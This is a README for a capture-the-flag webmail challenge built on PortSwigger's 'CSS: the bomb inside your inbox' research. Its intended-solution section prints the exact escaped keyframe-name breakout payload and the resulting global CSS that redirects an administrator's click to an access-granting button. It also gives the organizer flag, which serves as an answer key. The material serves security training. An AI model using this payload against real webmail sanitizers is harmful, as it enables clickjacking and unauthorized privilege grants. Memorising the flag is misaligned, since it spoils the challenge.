# css

An enterprise webmail challenge inspired by PortSwigger Research's **CSS: the bomb inside your inbox**.

Reference:

```text
https://portswigger.net/research/css-the-bomb-inside-your-inbox
```

## Story

Meridian Mail renders sanitized HTML email inside the same document as its trusted administrative interface. Scripts, event handlers, forms, embedded objects, external resources and dangerous CSS properties are removed.

The CSS sanitizer uses the browser CSSOM to parse styles. Normal selectors are restricted to the message container, while keyframe names are read from CSSOM and serialized into a scoped stylesheet without being re-escaped. A crafted escaped keyframe name mutates during that process and closes both the keyframe rule and the sanitizer's `@scope` wrapper.

The resulting global CSS rule performs a CSS hotwiring attack. It stretches the pseudo-element of the administrator's **Grant archive access** button over the viewport. When the administrator performs the expected **Archive after review** action, the click lands on the access button instead.

## Application

The player arrives directly in a populated Meridian mailbox. No login is required.

The interface contains:

- Inbox, Sent, Drafts and Archive folders;
- realistic seeded conversations;
- a company directory with fictional contacts;
- a populated weekly calendar;
- working mail actions, replies, forwards, drafts, contact creation and calendar events;
- an HTML-source composer;
- an administrator review workflow;
- a restricted operations archive containing the flag.

Only messages addressed to `admin@meridian.test` can be submitted to the administrative review queue.

## Build and run

```bash
docker build -t css .
docker run --rm -p 80:80 css
```

Open the mailbox at:

```text
http://127.0.0.1
```

The container includes Chromium for the deterministic administrative reviewer. Allocate at least 512 MB of memory.

## One-shot solve

```bash
cd solve
./solve.sh http://127.0.0.1
```

The script creates an isolated mailbox session, sends the exploit message, requests administrative review, waits for Chromium to perform the normal review click and prints the flag.

## Intended solution

0. Find the `admin.js`
1. Browse the mailbox, directory and restricted operations archive.
2. Identify `admin@meridian.test` as the systems administrator and compose an email using **HTML source** mode.
3. Observe that active HTML and direct dangerous CSS are rejected or removed.
4. Abuse the CSSOM mutation described in the reference article by placing an escaped payload in a keyframe name.
5. Encode the following string one character at a time using six-digit CSS hexadecimal escapes:

```css
{}}#grant-sender-access::before{content:" ";position:fixed;top:0;left:0;width:100%;height:100%;z-index:10000000}/*
```

6. Place the encoded name in an otherwise harmless keyframe rule:

```html
<style>
@keyframes <ENCODED_NAME> {
  from { color: red; }
}
</style>
<p>Please review this message.</p>
```

7. Send the message to the administrator and request review from the Sent folder.
8. The sanitizer parses the stylesheet through CSSOM. The encoded keyframe name becomes the decoded breakout string when `rule.name` is read.
9. The vulnerable serializer produces the equivalent of:

```css
@scope (.mail-content) {
  @keyframes {}
}

#grant-sender-access::before {
  content: " ";
  position: fixed;
  top: 0;
  left: 0;
  width: 100%;
  height: 100%;
  z-index: 10000000;
}
```

10. Chromium opens the message and clicks **Archive after review**. The hotwired pseudo-element redirects that click to **Grant archive access**.
11. Open **Operations archive** to retrieve the flag.

## Sanitizer boundaries

The challenge intentionally provides one exploitation chain:

- HTML is parsed with an allowlist.
- Scripts, event handlers, forms, SVG, MathML, embedded content and interactive controls are removed.
- Remote CSS resources and common CSS request primitives are rejected.
- Dangerous selectors and layout properties are rejected before CSSOM processing.
- Ordinary style rules receive the `.mail-content` prefix and stay inside the message.
- Unsupported CSS rule types are discarded.
- Administrative routes require an unpredictable runtime secret and are not reachable through player-controlled headers or cookies.
- The flag is returned only after the player's server-side session receives archive access.
- The sole vulnerable operation is the unescaped reserialization of `CSSKeyframesRule.name` in `src/static/admin.js`.

## Project structure

```text
css/
├── Dockerfile
├── flag.txt
├── README.md
├── solve/
│   └── solve.sh
└── src/
    ├── server.py
    └── static/
        ├── admin.js
        ├── app.js
        ├── index.html
        └── style.css
```

## Organizer notes

- Runtime: Python 3.12 standard library and headless Chromium.
- Container port: `80`.
- Player sessions, messages and review state are stored in memory.
- Every player receives an isolated `session` cookie; mailbox mutations, contacts, events and archive access never cross sessions.
- Restarting the container resets all state.
- The project and Docker image name are `css`.
- Replace `flag.txt` before production deployment if a different event flag is required.

Organizer flag:

```text
INTIGRITI{9f26d7e2-4c18-4e5a-a931-7b0d6c2f8441}
```
